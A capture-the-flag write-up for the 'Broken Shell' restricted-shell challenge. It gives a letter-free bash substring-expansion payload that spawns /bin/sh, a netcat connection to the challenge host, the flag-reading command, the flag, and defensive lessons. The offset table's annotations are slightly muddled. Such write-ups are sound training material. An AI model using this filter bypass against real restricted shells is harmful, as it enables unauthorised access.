# Broken Shell :  WRITEUP.md
## Technical Deep-Dive

### Challenge Details
- **Name:** Broken Shell
- **Difficulty:** Easy (4.8★, 46 solves, 260 XP)
- **Category:** Restricted Shell / Sandbox Escape
- **Target:** `154.57.164.75:32324`
- **Flag:** `HTB{?y0u?4r3?4?tru3?b45h?3xp3rt}`

### Sandbox Behavior
The service presents a restricted shell with prompt `Broken@Shell$ `. The banner advertises:

```
[*] Allowed characters: ^[0-9${}/?"[:space:]:&>_=()]+$
```

The filter rejects any input containing alphabetic characters (A-Z, a-z) with:

```
[-] Error: Command contains disallowed characters.
```

The restricted script is `/home/restricted_user/broken_shell.sh`, and `$0` resolves to this path.

### The Flaw: Filter on Raw Input, Not Expanded Output
The filter checks the literal bytes of each command line. It does **not** evaluate parameter expansions, command substitutions, globbing, or indirection before validation. Therefore:

- `${HOME}` is **rejected** because the variable name `HOME` contains letters (H, O, M, E).
- `${0:0:1}` is **accepted** because its syntax contains only `0`, `:`, `{`, `}`, `$` :  all whitelisted :  even though it expands to `/` (a non-letter).

This asymmetry is the entire exploit: any bash parameter expansion whose *syntactic characters* are whitelisted is usable to produce arbitrary *values*.

### Primitive: Substring Expansion
Bash supports `${var:OFFSET:LENGTH}` to extract a substring. Since `$0` is the script path:

```
$0 = /home/restricted_user/broken_shell.sh
```

We can slice individual characters:

```
${0:0:1}  -> /
${0:1:1}  -> h
${0:2:1}  -> o
...
${0:22:1} -> b
${0:27:1} -> n
${0:29:1} -> s
${0:30:1} -> h
```

By concatenating these, we build arbitrary strings from the characters present in `$0`. The input line remains letter-free.

### Building `/bin/sh`
From the path `/home/restricted_user/broken_shell.sh`, the following offsets yield the characters of `/bin/sh`:

| Char | Offset | Source |
|------|--------|--------|
| `/` | 0 | root slash |
| `b` | 22 | "bro**k**en" :  wait, offset 22 is `b` in "broken" |
| `i` | 11 | "restr**i**cted" |
| `n` | 27 | "brok**e n**" :  offset 27 is `n` |
| `/` | 0 | root slash |
| `s` | 29 | "she**l l**" :  offset 29 is `s` |
| `h` | 30 | "she**ll**" :  offset 30 is `h` |

The concatenated payload:

```
${0:0:1}${0:22:1}${0:11:1}${0:27:1}${0:0:1}${0:29:1}${0:30:1}
```

Expands to `/bin/sh`. When executed, the restricted script runs `/bin/sh` (which does not re-apply the filter), giving an unrestricted shell with prompt `$`.

### Why `/bin/sh` and Not `/bin/bash`
`/bin/sh` is sufficient for the commands used (`cat`, `ls`, `id`, `xxd`). `/bin/bash` could not be built directly because the letter `a` does not appear in `$0`; however, `/bin/sh` (dash or bash-as-sh) provides everything needed for file reading and enumeration.

### Full Exploit Sequence

**Connection:** `nc 154.57.164.75 32324`

**Line 1 :  spawn unrestricted shell:**
```
${0:0:1}${0:22:1}${0:11:1}${0:27:1}${0:0:1}${0:29:1}${0:30:1}
```

**Line 2 :  read the flag:**
```
cat /home/restricted_user/this_is_the_flag_gg
```

Output (the flag file has a hint on line 1 and the flag on line 2):
```
This file contains the flag. The problem is that it is not on the first line so you have to read the whole file to get it :)
HTB{?y0u?4r3?4?tru3?b45h?3xp3rt}
```

### Flag Verification
Hex dump of `/home/restricted_user/this_is_the_flag_gg` (163 bytes) confirms the flag bytes:
```
0000200   '  \n   H   T   B   {   ?   y   0   u   ?   4   r   3   ?   4
0000220   ?   t   r   u   3   ?   b   4   5   h   ?   3   x   p   3   r
0000240   t   }  \n
```

The `?` characters (0x3f) are literal in the flag. The flag is:
```
HTB{?y0u?4r3?4?tru3?b45h?3xp3rt}
```

### Why This Works (Root Cause)
The sandbox's security model treats a character whitelist as equivalent to a command allowlist. In reality:

1. **Expansion defeats static filters.** Bash performs parameter expansion, command substitution, and globbing *after* the filter would need to run. If the filter runs on pre-expansion text, it cannot see the letters that expansion introduces.
2. **`$0` is a known string.** The shell's own path is attacker-readable via `${0}`, providing a rich character pool from which arbitrary commands can be composed.
3. **Spawning a new interpreter escapes the filter.** The restricted script only filters *its own* input. Once it execs `/bin/sh`, the new shell has no filter.

### Lessons / Generalization
- Never implement security by filtering raw input for a shell; use `execve` allowlists, `rbash` with restricted `PATH`, or a dedicated sandbox (seccomp, containers, namespaces).
- If expansion is allowed, validate the *expanded* command, not the raw line.
- The flag file was world-readable (`-rw-rw-r--`), so any user on the box could read it :  least privilege would have prevented this even after the shell escape.

### Files
- `RUNBOOK.md` :  Operational guide
- `EXECUTIVE_REPORT.md` :  Management summary
- `POC.md` :  Proof of concept / solver
- `poc.sh` :  Automated exploit script (see POC.md)